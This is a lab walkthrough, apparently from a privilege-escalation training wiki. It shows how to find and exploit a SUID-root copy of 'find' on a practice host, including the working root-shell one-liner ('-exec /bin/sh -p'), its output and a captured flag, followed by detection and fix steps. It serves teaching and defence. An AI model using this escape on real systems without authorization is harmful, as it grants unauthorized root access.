# C01 · Station A — SUID `find` · ★☆☆☆

> **Chapter:** [[Chapter-01-Overview]] · **Next:** [[C01-Station-B-GTFOBins-python]]
> **Host:** `hollow-fileproc-01` (`target-suid`) · **Target:** `/usr/local/bin/suid-find` (SUID root)
> **The bug:** a root-owned SUID copy of `find`. `find -exec` runs any command as root → root shell.

The easiest win in the lab, and the most reusable: dozens of tools (`awk`, `less`, `vim`, `env`, `sed`, `perl`, `python3`, `tar`, `unzip`…) have the same SUID shape and the same one-line [GTFOBins](https://gtfobins.github.io/) recipe.

---

## 1. Exploit — do this first

```bash
labuser1@target-suid:~$ /usr/local/bin/suid-find . -maxdepth 0 -exec /bin/sh -p \; -quit
sh-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) groups=1001(labuser1)
sh-5.2# cat /root/flag.txt
R2R{su1d_b1ts_are_forever_check_your_perms}
```

| Token | What it does |
|---|---|
| `/usr/local/bin/suid-find` | the SUID copy — **not** `/usr/bin/find`, which has no root |
| `. -maxdepth 0` | match one path (the start dir); don't walk the tree |
| `-exec /bin/sh -p \;` | run `/bin/sh` for that one match |
| `-p` | keep the root EUID — **without it the shell drops back to labuser1** |
| `\;` | ends the `-exec` clause (escaped so your shell passes a literal `;`) |

---

## 2. How you find it

```bash
labuser1@target-suid:~$ find / -perm -4000 -type f 2>/dev/null
/usr/local/bin/suid-find      # ← not standard. an s-bit here is the bug.
...
labuser1@target-suid:~$ ls -l /usr/local/bin/suid-find
-rwsr-xr-x 1 root root ...    # mode 4755, owner root, the 's' is the SUID bit
```

`find / -perm -4000 -type f` lists every SUID file; `2>/dev/null` drops the permission-denied noise. Nothing in `/usr/local/bin` is SUID on a stock Ubuntu, so `suid-find` stands out — it's a plain `cp` of GNU `find`, so it still has `-exec`.

---

## 3. Why it works

SUID sets the process EUID to the file's owner (root). `find -exec` forks and runs your command with that EUID, and `/bin/sh -p` keeps it — so the shell is root. Without `-p`, the shell resets EUID to your real UID (1001) at startup and you land back as labuser1.

Watch it flip with a single swap — same `-exec id`, different `find`:

```bash
labuser1@target-suid:~$ /usr/bin/find        . -maxdepth 0 -exec id \;   # real find, no SUID
uid=1001(labuser1) gid=1001(labuser1) groups=1001(labuser1)
labuser1@target-suid:~$ /usr/local/bin/suid-find . -maxdepth 0 -exec id \;   # the SUID copy
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) groups=1001(labuser1)
```

---

## 4. Pitfalls

- **Forgetting `-p`** → you get a shell, but as labuser1. Always `-p`.
- **`;` instead of `\;`** → `find: missing argument to -exec`. Escape it (`\;`) or quote it (`';'`).
- **Running `/usr/bin/find`** → the system copy isn't SUID. Use the full path to `suid-find`.
- **`LD_PRELOAD` won't help** — the loader strips it for SUID binaries (`AT_SECURE`). The library attack is its own station: [[C01-Station-E-Shared-Object-Hijack]].

---

## 5. Detect & fix

- **Detect:** nothing outside `/usr/bin` and `/usr/sbin` should carry the SUID bit — `find /usr/local /opt /home -perm -4000 -type f` and diff against a gold-image baseline. Full recipes (GTFOBins-name sweep, auditd rule) are in [[Blue-Team-Playbook]].
- **Fix:** strip it (`chmod 0755 /usr/local/bin/suid-find`) or remove the duplicate (`rm`). Structurally: never SUID a general-purpose tool, and mount `/home`, `/tmp`, `/dev/shm` with `nosuid`.

---

## 6. What you learned

- A SUID bit on a general-purpose tool is a root shell — look the binary up on [GTFOBins](https://gtfobins.github.io/) rather than memorising recipes.
- Put `-p` on every SUID shell escape you ever write.
- Same idea, different trigger: [[C03-Station-A-GTFOBins-sudo-find]] is the exact same `find -exec`, granted by `sudo` instead of the SUID bit.

> Next: [[C01-Station-B-GTFOBins-python]] · Related: [[SUID-Privesc-Reference]] · [[Blue-Team-Playbook]]
